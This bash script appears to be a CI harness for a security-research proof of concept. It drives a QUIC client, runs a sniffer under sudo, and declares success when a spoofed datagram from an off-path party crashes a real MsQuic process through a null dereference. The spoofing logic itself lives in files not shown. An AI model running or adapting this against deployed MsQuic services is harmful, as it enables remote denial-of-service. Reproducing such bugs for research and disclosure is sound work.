#!/usr/bin/env bash
set -Eeuo pipefail
ROOT="security-research/msquic-v2-retry-null-deref"
APP="$ROOT/quic-punch-app/bin/Release/net10.0/MsQuicPunchE2E.dll"
RESULTS="$GITHUB_WORKSPACE/msquic-punch-results/client"
mkdir -p "$RESULTS"
export DOTNET_ROLL_FORWARD=LatestPatch
export DYLD_LIBRARY_PATH="$MSQUIC_LIB_DIR${DYLD_LIBRARY_PATH:+:$DYLD_LIBRARY_PATH}"
ulimit -c unlimited || true
python3 "$ROOT/quic-punch-client.py"
PEER="$(python3 -c 'import json;print(json.load(open("msquic-punch-results/client/client-punch.json"))["server_peer"])')"
PEER_IP="${PEER%:*}"; PEER_PORT="${PEER##*:}"
sudo -E python3 "$ROOT/quic-punch-sniffer.py" "$PEER_IP" "$PEER_PORT" 4569 >"$RESULTS/sniffer.log" 2>&1 &
SNIFFER=$!
cleanup(){ set +e; kill "$SNIFFER" 2>/dev/null; wait "$SNIFFER" 2>/dev/null; }
trap cleanup EXIT
sleep 1
QUIC_REMOTE_IP="$PEER_IP" QUIC_REMOTE_PORT="$PEER_PORT" QUIC_LOCAL_PORT=4569 dotnet "$APP" client >"$RESULTS/client.log" 2>&1 &
PID=$!
for _ in $(seq 1 90); do
  if [ -s "$RESULTS/client-connected.txt" ]; then break; fi
  if ! kill -0 "$PID" 2>/dev/null; then cat "$RESULTS/client.log"; exit 1; fi
  sleep 1
done
test -s "$RESULTS/client-connected.txt" || { echo "FAIL: MsQuic QUIC handshake not established"; cat "$RESULTS/client.log"; exit 1; }
python3 - "$RESULTS/client-ready.json" "$PEER" <<'PY'
import json,pathlib,sys
pathlib.Path(sys.argv[1]).write_text(json.dumps({"connected":True,"server_peer":sys.argv[2],"local_port":4569},indent=2)+"\n")
PY
python3 "$ROOT/nettest-coord.py" publish "client-ready.json" "$RESULTS/client-ready.json"
set +e
wait "$PID"
RC=$?
set -e
echo "CLIENT_EXIT=$RC" | tee "$RESULTS/client-exit.txt"
python3 - "$RESULTS/client-exit.json" "$RC" <<'PY'
import json,pathlib,sys
pathlib.Path(sys.argv[1]).write_text(json.dumps({"exit_code":int(sys.argv[2])},indent=2)+"\n")
PY
python3 "$ROOT/nettest-coord.py" publish "client-exit.json" "$RESULTS/client-exit.json"
sleep 1
cleanup;trap - EXIT
cat "$RESULTS/client.log";cat "$RESULTS/sniffer.log" || true
if [ -s "$RESULTS/spoof-received.json" ] && { [ "$RC" -eq 139 ] || [ "$RC" -eq 134 ]; }; then echo "PASS: spoofed peer datagram reached and crashed real MsQuic"; exit 0; fi
echo "FAIL: no confirmed off-path MsQuic crash";exit 1
